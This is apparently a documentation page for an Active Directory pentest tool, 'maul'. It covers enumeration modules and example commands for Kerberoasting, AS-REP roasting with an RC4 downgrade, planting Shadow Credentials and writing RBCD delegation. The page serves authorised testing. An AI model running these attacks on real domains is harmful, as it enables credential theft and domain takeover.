# Modules Overview

> Modules are enumeration checks that run under `maul enum`. They are NOT standalone commands.
> Use `-M` to select specific modules: `maul enum -M domain,creds,adcs`
> Without `-M`, all modules run by default.

## Module Reference

| Module | Description | Checks | OPSEC safe | Needs SMB |
|--------|-------------|--------|-----------|-----------|
| `domain` | Domain config, password policy, trusts, DCs, LDAP/SMB signing | 10 | yes | yes (SMB signing check) |
| `creds` | Kerberoastable, AS-REP roastable, SYSVOL credential exposure | 6 | yes | yes (SYSVOL scan) |
| `delegation` | Unconstrained, constrained, and RBCD delegation | 3 | yes | no |
| `accounts` | Privileged group membership, adminCount, SID history, stale accounts | 7 | yes | no |
| `rights` | DCSync rights, dangerous ACLs on AD objects, OU permissions | 3 | yes | no |
| `adcs` | AD CS CA enumeration, ESC1–ESC16 certificate template vulnerability checks | 15 | yes | no |
| `gpo` | GPO permissions, links, local group membership via GPP | 4 | yes | yes (GptTmpl.inf) |
| `computer` | LAPS deployment, outdated OS, infrastructure servers, stale computers | 5 | yes | no |
| `application` | Exchange detection, PrivExchange, SCCM/ConfigMgr, AD FS | 4 | yes | no |

All modules are OPSEC-safe at v0.1 — `--opsec` currently skips nothing. All checks are LDAP-based enumeration; no modifications, no ticket requests, no brute force.

The `creds` and `gpo` modules make SMB connections to SYSVOL. If the account doesn't have SMB access, those specific sub-checks are skipped with an INFO finding and everything else still runs.

The `adcs` module (`ESC8`) makes an HTTP `GET` to `http://<ca_host>/certsrv/` to check if the web enrollment endpoint is up. This is the only non-LDAP network request.

---

## Running Modules

### Run all modules (default)

```bash
maul enum -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1
```

### Run specific modules

```bash
maul enum -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 -M domain,creds,adcs
```

### Run a single module

```bash
maul enum -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 -M delegation
```

### List available modules

```bash
maul enum --list-modules
```

### Filter output severity

By default, INFO findings are hidden unless `-v` is used.

```bash
# Show only HIGH and above
maul enum ... --min-severity high

# Show everything including INFO
maul enum ... -v

# or
maul enum ... --min-severity info
```

---

## Offensive Commands

Beyond `enum`, Maul has standalone offensive operations. See [Offensive Commands](Offensive-Commands) for full details.

| Command | What it does |
|---------|-------------|
| `maul kerberoast` | Request TGS tickets for all kerberoastable accounts and print/save hashes |
| `maul asreproast` | Send AS-REQ without pre-auth, collect AS-REP hashes |
| `maul shadow-creds` | Add/list/remove Shadow Credentials on a target account (needs write to `msDS-KeyCredentialLink`) |
| `maul rbcd` | Read, write, or remove Resource-Based Constrained Delegation on a target |

```bash
# Kerberoast to a file
maul kerberoast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 -o hashes.txt

# RC4-downgrade (easier to crack)
maul kerberoast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 --rc4-only -o hashes.txt

# AS-REP roast
maul asreproast -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 -o asrep.txt

# Shadow credentials — add to a computer account
maul shadow-creds -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action add -o srv01.pfx

# Shadow credentials — list existing
maul shadow-creds -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action list

# Shadow credentials — remove by device ID
maul shadow-creds -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action remove --device-id <guid>

# RBCD — read current delegation
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action read

# RBCD — grant delegation
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action write --delegate-from controlled$

# RBCD — clear
maul rbcd -d ellingson.com -u e.belford -p 'Hack_The_Planet!' --dc 10.0.0.1 \
  --target srv01$ --action remove
```
